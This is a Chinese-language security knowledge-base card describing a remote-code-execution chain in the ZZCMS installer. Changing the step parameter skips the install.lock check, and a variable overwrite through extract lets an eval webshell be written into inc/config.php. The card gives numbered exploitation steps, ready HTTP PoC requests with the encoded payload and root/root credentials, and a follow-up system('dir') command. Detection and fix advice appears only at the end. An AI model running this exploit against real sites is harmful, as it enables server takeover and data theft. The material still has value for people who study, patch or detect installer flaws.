---
id: web-php-rce-zzcms-install-step-lock-bypass-extract-config-code-injection
title: ZZCMS 安装向导重装绕过：只改 step 跳过 install.lock 检测，extract 覆盖 url 变量把 PHP 代码写进 inc/config.php getshell
type: scenario
domain: web
path: web/php/rce
technique: zzcms-install-step-bypass-extract-config-injection
tags:
- php
- cms
- zzcms
- installer
- reinstall
- install-lock
- extract
- variable-overwrite
- config-injection
- code-injection
- getshell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1264
  verified_at: '2026-12-14T18:20:01+08:00'
  notes: 已对照原文与截图核对：extract EXTR_SKIP 变量覆盖、仅 step_1 检测 install.lock、step 5 str_replace 写 inc/config.php、payload 与访问 config.php?cmd= 执行回显均一致（图 01 step=2 改包、图 02 表单 payload、图 03 dir 回显）；原文未标注具体版本，已 clear
url: /docs/web/php/rce/web-php-rce-zzcms-install-step-lock-bypass-extract-config-code-injection/
draft: false
kb_aliases:
- 重装getshell
- install.lock 绕过
- step 参数绕过安装锁
- extract 变量覆盖
- config.php 代码注入
- 安装向导 getshell
---

## 一句话结论

ZZCMS 安装向导 `install/index.php` 只用 `step` 参数选择 `include 'step_'.$step.'.php'`，而 `install.lock` 检测只写在 step 1 中；攻击者直接 POST `step=2`/`step=5` 即可跳过“已安装”检查重新进入安装流程，再借 `extract($_POST, EXTR_SKIP)` 覆盖 `$url`，让 step 5 的 `str_replace` 把 `');eval($_GET['cmd']);//` 写进 `../inc/config.php`，访问任意包含该配置的页面即执行 PHP 代码，形成 getshell。

## 原理

- **安装锁只在 step 1 检查**：`install/index.php` 中 `$step = isset($_POST['step']) ? $_POST['step'] : 1;`，随后 `switch($step)` 对每个分支执行 `include 'step_'.$step.'.php'`；只有 `step_1.php` 里判断 `file_exists("install.lock")`，其它步骤文件没有该检查。抓包把 `step=1` 改成 `step=2`（或直接 `step=5`）就绕过安装锁，进入安装界面。
- **变量覆盖**：`install/index.php` 开头 `if($_POST) extract($_POST, EXTR_SKIP); if($_GET) extract($_GET, EXTR_SKIP);`。`EXTR_SKIP` 只跳过已存在变量，`$url`、`$db_host`、`$db_user`、`$db_pass`、`$db_port`、`$db_name` 等在脚本中尚未赋值，均可由请求参数直接设置。
- **配置写回点的代码注入**：step 5 先 `connect($db_host,$db_user,$db_pass,'',$db_port)` 并 `select_db($db_name)`（库不存在会尝试 `CREATE DATABASE $db_name`），然后读取 `../inc/config.php`，对每个配置项执行 `str_replace("define('siteurl','".siteurl."')","define('siteurl','$url')",$str)` 等替换后 `fopen($fp,"w+")` 写回。替换串里的 `$url` 未做任何转义。
- **payload 形态**：`url` 传入 `');eval($_GET['cmd']);//` 时，写回 config.php 的片段变为：
  `define('siteurl','');eval($_GET['cmd']);//')`
  即先闭合 `siteurl` 字符串并结束 `define`，再追加 `eval($_GET['cmd']);`，`//` 注释掉行尾残余；`inc/config.php` 被站点公共文件包含，访问 `/inc/config.php?cmd=system('dir');` 或任意包含它的页面并带 `cmd` 参数即执行任意 PHP 代码。
- **为什么成立**：安装向导把“用户可控变量”当成“配置值”写进可执行 PHP 文件，且安装锁检查放在单个步骤里而不是入口统一校验；安装完成后 `install/` 目录未删除，重装入口仍然可达。

## 触发条件

- 目标使用同款安装向导（`install/index.php` + `step_*.php`，原文安装页面标识为 ZZCMS 产品招商版；原文未标注具体版本）。
- `/install/index.php` 可从外部访问且安装目录未删除；存在 `install.lock` 也不影响（step 参数可绕过）。
- `inc/config.php` 对 Web 进程可写，且站点包含该配置文件。
- step 5 需要数据库连接成功：攻击者需提供可连通的数据库主机/账号/口令（原文先通过登录 SQL 注入拖库获得 root/root，见关联卡），或利用默认/已知凭据。
- PHP 未禁用 `eval` 等语言结构（eval 不是函数，disable_functions 无法禁用）。

## 利用步骤

1. 访问 `/install/`，确认安装向导页面存在；抓取 step 1 请求。
2. 将 POST 的 `step` 改为 `2`（或 `5`），绕过 `install.lock` 检测进入安装流程。
3. 填写数据库信息（host/port/user/pass/dbname，需真实可连；可通过关联的登录 SQL 注入获取），在“网站访问地址”字段填入 payload `');eval($_GET['cmd']);//`，提交 step 5。
4. 安装流程把 payload 写入 `../inc/config.php`。
5. 请求 `/inc/config.php?cmd=system('dir');`（或任意包含 config.php 的页面带 cmd 参数）执行命令，确认回显后换用一句话木马/文件写入进一步控制。

## PoC

```http
POST /install/index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

step=2
```

```http
POST /install/index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

step=5&db_host=localhost&db_port=3306&db_user=root&db_pass=root&db_name=zzcms&url=%27%29%3Beval%28%24_GET%5B%27cmd%27%5D%29%3B%2F%2F
```

```text
# url 解码后：');eval($_GET['cmd']);//
# 写入 inc/config.php 的片段：
# define('siteurl','');eval($_GET['cmd']);//')
```

```http
GET /inc/config.php?cmd=system(%27dir%27); HTTP/1.1
Host: target
```

说明：原文在真实站点实测 step=2 绕过（Burp 截图）、安装表单填入 payload、访问 `/inc/config.php?cmd=system('dir')` 返回目录列表（截图），链路完整；本 worker 未复跑。

## 变体与关联

- 变体：可注入字段不限于 `url`；`logourl` 替换同样使用 `$url`，且 `$db_host`/`$db_name` 等也进入 `str_replace` 的替换串，可按同样方式闭合单引号注入代码。
- 变体：若 `install.lock` 检测不在入口而在某个步骤，任何“跳步/改 step”思路都可能绕过；同类安装器问题见 [[web-php-rce-dcr-cms-install-tablepre-config-injection]]（tablepre 直接拼接写配置）、[[web-php-rce-74cms-site-domain-config-var-export-injection]]（后台配置写 url.php）。
- 关联：[[web-generic-sqli-zzcms-logincheck-getip-xff-update-injection]]（同文先通过登录 SQL 注入拖库，获得 step 5 所需的数据库口令）；[[web-generic-auth-oa-setup-unauth-reinstall-admin-password]]、[[web-generic-auth-testlink-default-admin-install-dir-reinstall]]（同类“安装目录未删/重装”思路，但目标是重置管理员口令而非写配置代码）。
- 边界：安装目录已删除、入口统一校验安装锁且无法跳步、config.php 不可写或不在 Web 目录、无法获得可连通的数据库凭据时，该链不成立。

## 检测与防御

- 检测：`/install/` 目录在安装完成后仍可访问；请求 `install/index.php` 带 `step` 且跳过 step 1；安装参数（尤其 `url`/`logourl`）含 `'`、`);`、`eval(`、`$_GET` 等；`inc/config.php` 内容出现 `?><?php`、`eval(`、`system(` 等异常代码；安装目录被重复提交。
- 修复：安装完成后删除 `install/` 目录；安装锁在入口统一校验（所有 step 之前），不只放在 step 1；写配置时对每个值使用 `var_export`/白名单（URL 只允许协议+域名+路径字符），不要把请求变量直接拼进 PHP 代码；`inc/config.php` 移出 Web 根或禁止直接访问。
- 加固：Web 进程对配置目录只读；安装过程要求一次性 token；对安装接口做来源限制与审计告警。
